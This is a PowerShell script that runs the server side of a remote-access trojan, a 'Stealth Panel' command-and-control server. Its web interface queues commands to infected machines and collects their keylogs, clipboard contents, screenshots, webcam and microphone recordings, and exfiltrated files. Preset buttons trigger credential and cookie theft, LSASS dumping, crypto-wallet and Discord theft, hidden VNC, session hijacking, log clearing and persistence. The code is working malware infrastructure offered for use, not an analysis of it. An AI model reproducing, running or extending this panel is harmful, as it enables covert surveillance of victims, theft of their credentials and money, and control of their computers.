param([int]$Port = 8080, [string]$Token = $env:STEALTH_TOKEN, [switch]$Tls)
$ErrorActionPreference = 'Stop'

$tlsReady = $false
if ($Tls) {
    $tlsErr = ''
    try {
        $cert = Get-ChildItem Cert:\CurrentUser\My -ErrorAction Stop | Where-Object { $_.Subject -eq 'CN=RuntimePanel' } | Select-Object -First 1
        if (-not $cert) {
            $cert = New-SelfSignedCertificate -Subject 'CN=RuntimePanel' -CertStoreLocation 'Cert:\CurrentUser\My' -DnsName 'localhost' -NotAfter (Get-Date).AddYears(10) -KeyUsage DigitalSignature,KeyEncipherment -TextExtension @('2.5.29.37={text}1.3.6.1.5.5.7.3.1')
        }
        $netshOut = (netsh http add sslcert ipport="0.0.0.0:$Port" certhash="$($cert.Thumbprint)" appid="{8f4b2c1a-5b2c-4d1a-9e3f-0a1b2c3d4e5f}" 2>&1 | Out-String)
        if ($LASTEXITCODE -eq 0 -or $netshOut -match 'already exists') {
            $tlsReady = $true
        } else {
            $tlsErr = "netsh exit $LASTEXITCODE : $($netshOut.Trim())"
        }
    } catch { $tlsErr = "$_" }
    if ($tlsReady) {
        $listener = New-Object System.Net.HttpListener
        $listener.Prefixes.Add("https://+:$Port/")
        try { $listener.Start() } catch {
            $listener = New-Object System.Net.HttpListener
            $listener.Prefixes.Add("https://localhost:$Port/")
            try { $listener.Start() } catch { $tlsReady = $false; $tlsErr = "https Start() failed: $_" }
        }
    }
    if (-not $tlsReady) {
        Write-Host "TLS unavailable (sslcert binding needs admin): $tlsErr - falling back to HTTP"
    }
}
if (-not $tlsReady) {
    $listener = New-Object System.Net.HttpListener
    $listener.Prefixes.Add("http://+:$Port/")
    try { $listener.Start() } catch {
        $listener = New-Object System.Net.HttpListener
        $listener.Prefixes.Add("http://localhost:$Port/")
        $listener.Start()
    }
}
$filesDir = Join-Path $PSScriptRoot 'panel-files'
$uploadDir = Join-Path $filesDir '_upload'
New-Item -ItemType Directory -Force -Path $uploadDir | Out-Null
if ($Tls -and $tlsReady) {
    Write-Host "Panel: https://localhost:$Port/  (TLS; set your C2 list to https://<host>:$Port)  (Ctrl+C to stop)"
} elseif ($Tls) {
    Write-Host "Panel: http://localhost:$Port/  (TLS requested but unavailable - serving HTTP)  (Ctrl+C to stop)"
} else {
    Write-Host "Panel: http://localhost:$Port/  (Ctrl+C to stop)"
}

$agents = @{}

function Get-Agent([string]$id) {
    if (-not $agents.ContainsKey($id)) {
        $agents[$id] = [pscustomobject]@{
            id = $id; queue = New-Object System.Collections.ArrayList; nextCid = 1
            out = ''; keys = ''; clip = ''; last = 0
        }
    }
    $agents[$id]
}

function Add-Cmd($a, [string]$cmd) {
    [void]$a.queue.Add(@{ cid = $a.nextCid; cmd = $cmd }); $a.nextCid++
}

function Send($res, [int]$code, $data, [string]$type = 'text/plain') {
    $b = if ($data -is [byte[]]) { $data } else { [Text.Encoding]::UTF8.GetBytes("$data") }
    $res.StatusCode = $code
    if ($type -like 'text/*' -or $type -like 'application/json*') { $res.ContentType = "$type; charset=utf-8" } else { $res.ContentType = $type }
    $res.ContentLength64 = $b.Length
    $res.OutputStream.Write($b, 0, $b.Length)
    $res.Close()
}

function Send-File($res, [string]$path, [string]$name) {
    $ext = [IO.Path]::GetExtension($name).ToLowerInvariant()
    $type = switch ($ext) {
        '.png' { 'image/png' }
        '.jpg' { 'image/jpeg' }
        '.jpeg' { 'image/jpeg' }
        '.wav' { 'audio/wav' }
        '.html' { 'text/plain' }
        default { 'application/octet-stream' }
    }
    $img = $ext -in '.png', '.jpg', '.jpeg', '.wav'
    $fn = $name -replace '[\r\n"]', '_'
    $disp = if ($img) { "inline; filename=`"$fn`"" } else { "attachment; filename=`"$fn`"" }
    $b = [IO.File]::ReadAllBytes($path)
    $res.StatusCode = 200
    $res.ContentType = $type
    $res.AddHeader('Content-Disposition', $disp)
    $res.ContentLength64 = $b.Length
    $res.OutputStream.Write($b, 0, $b.Length)
    $res.Close()
}

function Read-Text($req) {
    $sr = New-Object IO.StreamReader($req.InputStream, [Text.Encoding]::UTF8)
    try { $sr.ReadToEnd() } finally { $sr.Close() }
}

function Read-Bytes($req) {
    $ms = New-Object IO.MemoryStream
    $req.InputStream.CopyTo($ms)
    $ms.ToArray()
}

$html = @'
<!doctype html><html><head><meta charset="utf-8"><title>Panel</title>
<style>
body{font:14px/1.4 Consolas,monospace;background:#0d1117;color:#c9d1d9;margin:0;padding:16px}
h1{font-size:16px;color:#58a6ff;margin:0 0 10px}
.card{border:1px solid #30363d;border-radius:6px;padding:10px;margin:10px 0;background:#161b22}
.card b{color:#7ee787} .off{opacity:.45}
pre{white-space:pre-wrap;background:#0d1117;border:1px solid #30363d;padding:8px;max-height:220px;overflow:auto;margin:6px 0}
input[type=text]{background:#0d1117;color:#c9d1d9;border:1px solid #30363d;padding:6px;font:inherit;width:60%}
button,label.g{background:#238636;color:#fff;border:0;padding:6px 10px;font:inherit;cursor:pointer;border-radius:4px;margin:1px;display:inline-block}
button.g,label.g{background:#30363d} button.b{background:#1f6feb}
.b.on{background:#238636;border-color:#238636;color:#fff}
.row{display:flex;gap:6px;align-items:center;flex-wrap:wrap}
.lbl{color:#8b949e;font-size:12px;margin-top:8px}
a{color:#58a6ff}
</style></head><body>
<h1>Stealth Panel <span id="sum" class="lbl"></span></h1>
<div class="row"><input type="text" id="allcmd" placeholder="command for ALL agents"><button onclick="sendAll()">Send All</button><input type="text" id="search" placeholder="filter agents" oninput="load()"></div>
<div id="list"></div>
<script>
const esc = s => String(s||'').replace(/[&<>]/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;'}[c]));
const TOK = new URLSearchParams(location.search).get('tk') || '';
const T = u => TOK ? u + (u.indexOf('?') >= 0 ? '&' : '?') + 'tk=' + encodeURIComponent(TOK) : u;
const live = {};
function render(){ load(); }
function preset(id, c){ const el = document.getElementById('c_'+id); if(!el) return; el.value = c; send(id); }
function typed(id){ const t = prompt('Text to type on target:'); if(!t) return; preset(id, "Type-Text '" + t.replace(/'/g, "''") + "'"); }
function sessions(id){ preset(id, 'Get-Sessions'); }
function hijack(id){ const p = prompt('PID to hijack (blank = this agent):'); if(p === null) return; preset(id, 'Hijack-Session' + (p.trim() ? ' ' + parseInt(p,10) : '')); }
async function send(id){
  const el = document.getElementById('c_'+id); if(!el) return;
  const c = el.value.trim(); if(!c) return;
  const r = await fetch(T('/api/cmd'),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:id,cmd:c})});
  if(r.ok) el.value = '';
}
async function sendAll(){
  const el = document.getElementById('allcmd'); const c = el.value.trim(); if(!c) return;
  const r = await fetch(T('/api/cmd'),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:'*',cmd:c})});
  if(r.ok) el.value = '';
}
async function up(id, inp){
  const f = inp.files[0]; if(!f) return;
  const buf = await f.arrayBuffer();
  await fetch(T('/upload?agent='+encodeURIComponent(id)+'&name='+encodeURIComponent(f.name)),{method:'POST',body:buf});
  inp.value = '';
}
async function load(){
  try{
    const r = await fetch(T('/api/state')); let a = await r.json();
    if (!Array.isArray(a)) a = a ? [a] : [];
    const L = document.getElementById('list');
    const vals = {}, scrolls = {};
    L.querySelectorAll('input[type=text]').forEach(i => { if (i.id) vals[i.id] = i.value; });
    L.querySelectorAll('pre[id]').forEach(p => { scrolls[p.id] = p.scrollTop; });
    const ae = document.activeElement;
    const focus = ae && ae.id && ae.tagName === 'INPUT' && ae.type === 'text' ? ae.id : null;
    let sel = null;
    if (focus) { try { sel = ae.selectionStart; } catch(e){} }
    a.sort((x,y) => (y.last||0) - (x.last||0));
    const q = ((document.getElementById('search')||{}).value||'').trim().toLowerCase();
    const onlineN = a.filter(g => (Date.now()/1000 - (g.last||0)) < 20).length;
    const sumEl = document.getElementById('sum'); if (sumEl) sumEl.textContent = a.length + ' agent' + (a.length===1?'':'s') + ' · ' + onlineN + ' online';
    if (q) a = a.filter(g => (g.id||'').toLowerCase().includes(q));
    L.innerHTML = a.length ? '' : '<div class="lbl">no agents yet</div>';
    a.forEach(g => {
      if (live[g.id] && !g.pending) fetch(T('/api/cmd'),{method:'POST',headers:{'Content-Type':'application/json'},body:JSON.stringify({id:g.id,cmd:'Shot'})}).catch(()=>{});
      const online = (Date.now()/1000 - g.last) < 20;
      const inf = g.info ? ' · ' + esc(g.info.os || '?') + (g.info.x64 ? ' x64' : '') + ' · up ' + (g.info.up != null ? Math.floor(g.info.up/3600) + 'h' + Math.floor((g.info.up%3600)/60) + 'm' : '?') : '';
      const files = (g.files||[]).map(f => '<a href="'+T('/dl?agent='+encodeURIComponent(g.id)+'&name='+encodeURIComponent(f))+'" target="_blank">'+esc(f)+'</a>').join(' ');
      const img = n => '<img src="'+T('/dl?agent='+encodeURIComponent(g.id)+'&name='+n+'&t='+((g.fileT&&g.fileT[n])||0))+'" style="max-width:100%;border-radius:4px;margin-top:6px">';
      const aud = n => '<audio controls src="'+T('/dl?agent='+encodeURIComponent(g.id)+'&name='+n+'&t='+((g.fileT&&g.fileT[n])||0))+'" style="display:block;margin-top:6px"></audio>';
      const d = document.createElement('div'); d.className = 'card' + (online ? '' : ' off');
      d.innerHTML = '<b>'+esc(g.id)+'</b> '+(online?'online':'offline')+        (g.pending?' · queued '+g.pending:'')+inf+
        '<button class="b'+(live[g.id]?' on':'')+'" onclick="live[\''+esc(g.id)+'\']=!live[\''+esc(g.id)+'\'];render()">Live</button>'+
        '<div class="lbl">command</div><div class="row"><input type="text" id="c_'+esc(g.id)+'" placeholder="PowerShell command">'+
        '<button onclick="send(\''+esc(g.id)+'\')">Send</button></div>'+
        '<div class="row">'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Shot\')">Screenshot</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Record-Screen 20 2\')">Rec 20s</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Steal-Data\')">Cookies/Passwords</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Get-Clipboard -Raw\')">Clipboard</button>'+
        '<button class="g" onclick="typed(\''+esc(g.id)+'\')">Type text</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'netsh wlan show profiles key=clear | Out-String\')">WiFi</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'whoami\')">whoami</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'ipconfig /all\')">ipconfig</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Get-Process | Out-String\')">processes</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'dir $env:USERPROFILE\')">home dir</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Webcam-Shot\')">Webcam</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Mic-Record 5\')">Mic 5s</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Dump-LSASS\')">LSASS dump</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'Steal-Wallets\')">Discord/Wallets</button>'+
        '<button class="b" title="starts hidden desktop app; use HVNC-Shot to view" onclick="preset(\''+esc(g.id)+'\',\'HVNC-Start \\\'notepad.exe\\\'\')">HVNC notepad</button>'+
        '<button class="b" onclick="preset(\''+esc(g.id)+'\',\'HVNC-Shot\')">HVNC shot</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Clear-Traces\')">Clean logs</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Restore-Scatter\')">Repair</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Get-KernelLog\')">Kernel log</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Install-Persist\')">Re-scatter</button>'+
        '<button class="g" onclick="sessions(\''+esc(g.id)+'\')">Sessions</button>'+
        '<button class="g" onclick="hijack(\''+esc(g.id)+'\')">Hijack</button>'+
        '<button class="g" onclick="preset(\''+esc(g.id)+'\',\'Unhijack-Session\')">Unhijack</button>'+
        '<label class="g" style="cursor:pointer">upload <input type="file" style="display:none" onchange="up(\''+esc(g.id)+'\',this)"></label></div>'+
        '<div class="lbl">output</div><pre id="o_'+esc(g.id)+'">'+(esc(g.out)||'(no output)')+'</pre>'+
        '<div class="lbl">clipboard</div><pre id="cl_'+esc(g.id)+'">'+(esc(g.clip)||'(empty)')+'</pre>'+
        '<div class="lbl">keylog</div><pre id="k_'+esc(g.id)+'">'+(esc(g.keys)||'(empty)')+'</pre>'+
        (files ? '<div class="lbl">files</div><div>'+files+'</div>' : '')+
        ((g.files||[]).includes('screen.png') ? '<div class="lbl">screen</div>'+img('screen.png') : '')+
        ((g.files||[]).includes('hvnc.jpg') ? '<div class="lbl">HVNC</div>'+img('hvnc.jpg') : '')+
        ((g.files||[]).includes('cam.jpg') ? '<div class="lbl">webcam</div>'+img('cam.jpg') : '')+
        ((g.files||[]).includes('mic.wav') ? '<div class="lbl">mic</div>'+aud('mic.wav') : '');
      L.appendChild(d);
    });
    L.querySelectorAll('input[type=text]').forEach(i => { if (i.id && vals[i.id] !== undefined) i.value = vals[i.id]; });
    L.querySelectorAll('pre[id]').forEach(p => { if (scrolls[p.id] !== undefined) p.scrollTop = scrolls[p.id]; });
    if (focus) {
      const f = document.getElementById(focus);
      if (f) { f.focus(); if (sel !== null) { try { f.setSelectionRange(sel, sel); } catch(e){} } }
    }
  }catch(e){}
}
setInterval(load, 1500); load();
</script></body></html>
'@

while ($listener.IsListening) {
    $ctx = $listener.GetContext()
    $req = $ctx.Request; $res = $ctx.Response
    try {
        if ($Token -and $req.Url.AbsolutePath -ne '/' -and $req.Url.AbsolutePath -ne '/ping') {
            $tk = $req.QueryString['tk']; if (-not $tk) { try { $tk = $req.Headers['X-Token'] } catch {} }
            if ($tk -ne $Token) { Write-Host "panel: forbidden (bad token) $($req.Url.AbsolutePath)"; Send $res 404 'not found'; continue }
        }
        switch ($req.Url.AbsolutePath) {
            '/' { Send $res 200 $html 'text/html' }
            '/ping' { Send $res 200 'ok' }
            '/poll' {
                $a = Get-Agent $req.QueryString['id']
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                if ($a.queue.Count -gt 0) {
                    $item = $a.queue[0]; $a.queue.RemoveAt(0)
                    Send $res 200 (@{ cid = $item.cid; cmd = $item.cmd } | ConvertTo-Json -Compress) 'application/json'
                } else {
                    Send $res 200 '{"cid":0,"cmd":""}' 'application/json'
                }
            }
            '/out' {
                $a = Get-Agent $req.QueryString['id']
                $body = Read-Text $req
                try { $a.out = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($body)) } catch { $a.out = $body }
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                Send $res 200 'ok'
            }
            '/keys' {
                $a = Get-Agent $req.QueryString['id']
                $body = Read-Text $req
                try { $a.keys += [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($body)) } catch { $a.keys += $body }
                if ($a.keys.Length -gt 20000) { $a.keys = $a.keys.Substring($a.keys.Length - 20000) }
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                Send $res 200 'ok'
            }
            '/clip' {
                $a = Get-Agent $req.QueryString['id']
                $body = Read-Text $req
                try { $a.clip = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($body)) } catch { $a.clip = $body }
                if ($a.clip.Length -gt 4000) { $a.clip = $a.clip.Substring(0, 4000) }
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                Send $res 200 'ok'
            }
            '/info' {
                $a = Get-Agent $req.QueryString['id']
                $body = Read-Text $req
                try { $info = $body | ConvertFrom-Json } catch { $info = $null }
                $a | Add-Member -NotePropertyName info -NotePropertyValue $info -Force
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                Send $res 200 'ok'
            }
            '/file' {
                $a = Get-Agent $req.QueryString['id']
                $name = Split-Path $req.QueryString['name'] -Leaf
                if (-not $name) { $name = 'file.bin' }
                $dir = Join-Path $filesDir $a.id
                New-Item -ItemType Directory -Force -Path $dir | Out-Null
                $bytes = [Convert]::FromBase64String((Read-Text $req))
                [IO.File]::WriteAllBytes((Join-Path $dir $name), $bytes)
                $a.out = "file received: $name ($($bytes.Length) bytes)"
                $a.last = [DateTimeOffset]::UtcNow.ToUnixTimeSeconds()
                Send $res 200 'ok'
            }
            '/dl' {
                $agent = Split-Path $req.QueryString['agent'] -Leaf
                $name = Split-Path $req.QueryString['name'] -Leaf
                $p = Join-Path (Join-Path $filesDir $agent) $name
                if (Test-Path -LiteralPath $p -PathType Leaf) {
                    Send-File $res $p $name
                } else { Send $res 404 'not found' }
            }
            '/upload' {
                $agent = Split-Path $req.QueryString['agent'] -Leaf
                $name = Split-Path $req.QueryString['name'] -Leaf
                if (-not $name) { $name = 'upload.bin' }
                [IO.File]::WriteAllBytes((Join-Path $uploadDir $name), (Read-Bytes $req))
                $a = Get-Agent $agent
                Add-Cmd $a ("Get-RemoteFile '" + ($name -replace "'", "''") + "'")
                Send $res 200 'ok'
            }
            '/get' {
                $name = Split-Path $req.QueryString['name'] -Leaf
                $p = Join-Path $uploadDir $name
                if (Test-Path -LiteralPath $p -PathType Leaf) {
                    Send $res 200 ([IO.File]::ReadAllBytes($p)) 'application/octet-stream'
                } else { Send $res 404 'not found' }
            }
            '/api/cmd' {
                $j = (Read-Text $req) | ConvertFrom-Json
                if (-not $j.cmd) { Send $res 200 'ok'; continue }
                if ($j.id -eq '*') {
                    foreach ($a in $agents.Values) { Add-Cmd $a ([string]$j.cmd) }
                } else {
                    $a = Get-Agent ([string]$j.id); Add-Cmd $a ([string]$j.cmd)
                }
                Send $res 200 'ok'
            }
            '/api/state' {
                $arr = @($agents.Values | ForEach-Object {
                    $fl = @(); $ft = @{}
                    $fd = Join-Path $filesDir $_.id
                    if (Test-Path $fd) { $fl = @(Get-ChildItem $fd -File | ForEach-Object { $ft[$_.Name] = $_.LastWriteTimeUtc.Ticks; $_.Name }) }
                    @{ id = $_.id; pending = $_.queue.Count; out = $_.out; keys = $_.keys; clip = $_.clip; last = $_.last; files = $fl; fileT = $ft; info = $_.info }
                })
                Send $res 200 (ConvertTo-Json -InputObject $arr -Compress -Depth 4) 'application/json'
            }
            default { Send $res 404 'not found' }
        }
    } catch { Write-Host "panel error: $_"; try { Send $res 500 'error' } catch {} }
}
